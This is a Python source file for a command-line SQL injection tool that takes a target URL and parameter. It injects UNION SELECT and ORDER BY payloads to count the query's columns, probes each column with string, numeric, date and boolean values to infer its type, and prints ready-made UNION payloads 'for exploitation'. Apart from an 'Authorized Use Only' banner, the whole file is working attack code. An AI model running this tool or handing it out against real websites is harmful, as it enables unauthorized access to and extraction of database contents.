import requests
import sys
from urllib.parse import urljoin, quote_plus

class SQLColumnTypeDetector:
    def __init__(self, target_url, vulnerable_param, num_columns=None):
        """
        Initialize the SQL column type detector
        
        Args:
            target_url: Target URL with SQL injection vulnerability
            vulnerable_param: Vulnerable parameter name
            num_columns: Number of columns (will detect if None)
        """
        self.target_url = target_url
        self.vulnerable_param = vulnerable_param
        self.num_columns = num_columns
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
    
    def detect_num_columns_union(self):
        """Detect number of columns using UNION SELECT method"""
        print("[*] Detecting number of columns using UNION method...")
        
        for num in range(1, 50):
            # Create UNION SELECT with increasing number of NULLs
            nulls = ", ".join(["NULL"] * num)
            payload = f"' UNION SELECT {nulls}-- -"
            
            # Construct URL
            if '?' in self.target_url:
                url = f"{self.target_url}&{self.vulnerable_param}={quote_plus(payload)}"
            else:
                url = f"{self.target_url}?{self.vulnerable_param}={quote_plus(payload)}"
            
            try:
                response = self.session.get(url, timeout=5)
                
                # Check for success (no SQL error)
                error_indicators = [
                    'error in your SQL syntax',
                    'unknown column',
                    'The used SELECT statements have a different number of columns',
                    'UNION',
                    'SQL syntax',
                    'MySQL',
                    'operand should contain'
                ]
                
                if response.status_code == 200:
                    page_text = response.text.lower()
                    if not any(error in page_text for error in error_indicators):
                        print(f"[+] Found {num} columns")
                        self.num_columns = num
                        return num
                    
                    # Check for specific UNION error
                    if 'different number of columns' in page_text:
                        continue  # Try next number
                        
            except Exception as e:
                print(f"[!] Error testing {num} columns: {e}")
                break
        
        print("[!] Could not determine number of columns")
        return None
    
    def detect_data_types_simple(self):
        """
        Simple data type detection for all columns
        Returns: Dictionary of column numbers to detected types
        """
        if not self.num_columns:
            print("[!] Number of columns not known")
            return None
        
        print(f"\n[*] Detecting data types for {self.num_columns} columns...")
        
        column_types = {}
        test_cases = [
            ('string', "'SQL_TYPE_TEST'", 'VARCHAR/TEXT'),
            ('integer', '123456', 'INTEGER'),
            ('float', '123.456', 'FLOAT/DECIMAL'),
            ('boolean', 'TRUE', 'BOOLEAN'),
            ('null', 'NULL', 'NULLABLE'),
            ('date', "'2024-01-01'", 'DATE'),
            ('datetime', "'2024-01-01 12:00:00'", 'DATETIME'),
            ('hex', "0x414243", 'BINARY/HEX')
        ]
        
        for col in range(1, self.num_columns + 1):
            print(f"\n[+] Testing column {col}:")
            column_types[col] = 'UNKNOWN'
            
            for test_name, test_value, type_label in test_cases:
                # Build payload with test value in target column
                select_parts = []
                for i in range(1, self.num_columns + 1):
                    if i == col:
                        select_parts.append(test_value)
                    else:
                        select_parts.append('NULL')
                
                union_select = ", ".join(select_parts)
                payload = f"' UNION SELECT {union_select}-- -"
                
                # Make request
                try:
                    if '?' in self.target_url:
                        url = f"{self.target_url}&{self.vulnerable_param}={quote_plus(payload)}"
                    else:
                        url = f"{self.target_url}?{self.vulnerable_param}={quote_plus(payload)}"
                    
                    response = self.session.get(url, timeout=5)
                    
                    if response.status_code == 200:
                        # Check for SQL errors
                        page_text = response.text.lower()
                        sql_errors = ['error', 'syntax', 'union', 'operand', 'type']
                        
                        if not any(error in page_text for error in sql_errors):
                            # Check if our test value appears (for non-NULL tests)
                            if test_name != 'null':
                                if str(test_value).strip("'") in response.text:
                                    column_types[col] = type_label
                                    print(f"  ✓ {type_label}")
                                    break
                            else:
                                # For NULL test, if no error, column accepts NULL
                                column_types[col] = 'NULLABLE'
                                print(f"  ✓ Column accepts NULL values")
                                break
                
                except Exception as e:
                    continue
            
            if column_types[col] == 'UNKNOWN':
                print(f"  ✗ Type unknown")
        
        return column_types
    
    def detect_data_types_advanced(self):
        """
        Advanced data type detection with more specific tests
        """
        if not self.num_columns:
            print("[!] Number of columns not known")
            return None
        
        print(f"\n[*] Advanced data type detection...")
        
        column_details = {}
        
        for col in range(1, self.num_columns + 1):
            print(f"\n--- Column {col} ---")
            column_details[col] = {
                'type': 'UNKNOWN',
                'size_limit': None,
                'nullable': False
            }
            
            # Test 1: Check if column accepts strings
            print("  Testing string compatibility...")
            string_tests = [
                ("Short string", "'ABC'"),
                ("Long string", "'" + "A" * 100 + "'"),
                ("Special chars", "'Test-123_@'")
            ]
            
            for test_desc, test_value in string_tests:
                if self._test_column_value(col, test_value, f"String: {test_desc}"):
                    column_details[col]['type'] = 'STRING/VARCHAR'
                    break
            
            # Test 2: Check numeric types
            if column_details[col]['type'] == 'UNKNOWN':
                print("  Testing numeric compatibility...")
                numeric_tests = [
                    ("Small int", "123"),
                    ("Large int", "999999999"),
                    ("Negative", "-123"),
                    ("Decimal", "123.456"),
                    ("Scientific", "1.23e+10")
                ]
                
                for test_desc, test_value in numeric_tests:
                    if self._test_column_value(col, test_value, f"Number: {test_desc}"):
                        if '.' in test_value or 'e' in test_value:
                            column_details[col]['type'] = 'FLOAT/DOUBLE'
                        else:
                            column_details[col]['type'] = 'INTEGER'
                        break
            
            # Test 3: Check date/time
            if column_details[col]['type'] == 'UNKNOWN':
                print("  Testing date/time compatibility...")
                date_tests = [
                    ("Date", "'2024-01-01'"),
                    ("Datetime", "'2024-01-01 12:30:45'"),
                    ("Timestamp", "CURRENT_TIMESTAMP"),
                    ("Time", "'12:30:45'")
                ]
                
                for test_desc, test_value in date_tests:
                    if self._test_column_value(col, test_value, f"Date: {test_desc}"):
                        column_details[col]['type'] = 'DATE/TIME'
                        break
            
            # Test 4: Check boolean
            if column_details[col]['type'] == 'UNKNOWN':
                print("  Testing boolean compatibility...")
                bool_tests = [("True", "TRUE"), ("False", "FALSE"), ("1", "1"), ("0", "0")]
                
                for test_desc, test_value in bool_tests:
                    if self._test_column_value(col, test_value, f"Boolean: {test_desc}"):
                        column_details[col]['type'] = 'BOOLEAN'
                        break
            
            # Test NULL compatibility
            if self._test_column_value(col, "NULL", "NULL test"):
                column_details[col]['nullable'] = True
            
            print(f"  Result: {column_details[col]['type']}" + 
                  (" (Nullable)" if column_details[col]['nullable'] else ""))
        
        return column_details
    
    def _test_column_value(self, col, test_value, test_description=""):
        """Test a specific value in a column"""
        select_parts = []
        for i in range(1, self.num_columns + 1):
            if i == col:
                select_parts.append(test_value)
            else:
                select_parts.append('NULL')
        
        union_select = ", ".join(select_parts)
        payload = f"' UNION SELECT {union_select}-- -"
        
        try:
            if '?' in self.target_url:
                url = f"{self.target_url}&{self.vulnerable_param}={quote_plus(payload)}"
            else:
                url = f"{self.target_url}?{self.vulnerable_param}={quote_plus(payload)}"
            
            response = self.session.get(url, timeout=5)
            
            if response.status_code == 200:
                page_text = response.text.lower()
                sql_errors = [
                    'error in your sql syntax',
                    'operand type clash',
                    'data type mismatch',
                    'conversion failed',
                    'invalid input syntax'
                ]
                
                # Check for absence of SQL errors
                return not any(error in page_text for error in sql_errors)
        
        except Exception:
            pass
        
        return False
    
    def detect_with_orderby(self):
        """
        Alternative method to detect column count using ORDER BY
        """
        print("[*] Detecting columns using ORDER BY method...")
        
        for num in range(1, 50):
            payload = f"' ORDER BY {num}-- -"
            
            try:
                if '?' in self.target_url:
                    url = f"{self.target_url}&{self.vulnerable_param}={quote_plus(payload)}"
                else:
                    url = f"{self.target_url}?{self.vulnerable_param}={quote_plus(payload)}"
                
                response = self.session.get(url, timeout=5)
                
                if response.status_code == 200:
                    page_text = response.text.lower()
                    if 'unknown column' in page_text or 'order by' in page_text:
                        print(f"[+] Found {num-1} columns")
                        self.num_columns = num - 1
                        return self.num_columns
            
            except Exception as e:
                print(f"[!] Error: {e}")
                break
        
        return None
    
    def run_detection(self, method='union'):
        """
        Run complete column type detection
        
        Args:
            method: 'union' or 'orderby' for column counting
        """
        print("=" * 60)
        print("SQL Column Data Type Detector")
        print("=" * 60)
        print(f"Target: {self.target_url}")
        print(f"Parameter: {self.vulnerable_param}")
        print("=" * 60)
        
        # Detect number of columns if not provided
        if not self.num_columns:
            if method == 'union':
                self.num_columns = self.detect_num_columns_union()
            else:
                self.num_columns = self.detect_with_orderby()
            
            if not self.num_columns:
                print("[!] Failed to detect number of columns")
                return
        
        # Detect data types
        print(f"\n[*] Starting data type detection for {self.num_columns} columns...")
        
        # Simple detection first
        simple_types = self.detect_data_types_simple()
        
        # Advanced detection
        advanced_details = self.detect_data_types_advanced()
        
        # Print summary
        print("\n" + "=" * 60)
        print("COLUMN DATA TYPE SUMMARY")
        print("=" * 60)
        print(f"Total columns: {self.num_columns}")
        print("\nDetected types:")
        
        for col in range(1, self.num_columns + 1):
            simple_type = simple_types.get(col, 'UNKNOWN') if simple_types else 'UNKNOWN'
            adv_type = advanced_details.get(col, {}).get('type', 'UNKNOWN') if advanced_details else 'UNKNOWN'
            nullable = advanced_details.get(col, {}).get('nullable', False) if advanced_details else False
            
            # Choose the more specific type
            final_type = adv_type if adv_type != 'UNKNOWN' else simple_type
            
            nullable_str = " (Nullable)" if nullable else ""
            print(f"  Column {col}: {final_type}{nullable_str}")
        
        print("=" * 60)
        
        # Provide injection examples
        print("\n[*] Example UNION payloads for exploitation:")
        for col in range(1, self.num_columns + 1):
            select_parts = []
            for i in range(1, self.num_columns + 1):
                if i == col:
                    select_parts.append(f"@@version")
                else:
                    select_parts.append('NULL')
            
            union_select = ", ".join(select_parts)
            payload = f"' UNION SELECT {union_select}-- -"
            print(f"  Column {col}: {payload}")
        
        return self.num_columns, simple_types, advanced_details


def main():
    """Command line interface"""
    
    # Example target (for demonstration only - use your own authorized target)
    # target_url = "http://testphp.vulnweb.com/artists.php?artist=1"
    # vulnerable_param = "artist"
    
    print("SQL Column Type Detector - Authorized Use Only!")
    print("-" * 50)
    
    target_url = input("Enter target URL: ").strip()
    if not target_url:
        print("[!] No URL provided")
        return
    
    vulnerable_param = input("Enter vulnerable parameter name: ").strip()
    if not vulnerable_param:
        print("[!] No parameter provided")
        return
    
    num_columns = input("Number of columns (press Enter to auto-detect): ").strip()
    if num_columns:
        try:
            num_columns = int(num_columns)
        except:
            print("[!] Invalid number, will auto-detect")
            num_columns = None
    
    detector = SQLColumnTypeDetector(target_url, vulnerable_param, num_columns)
    
    method = input("Detection method (union/orderby) [union]: ").strip().lower()
    if method not in ['union', 'orderby']:
        method = 'union'
    
    detector.run_detection(method)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        sys.exit(0)
    except Exception as e:
        print(f"[!] Error: {str(e)}")
        sys.exit(1)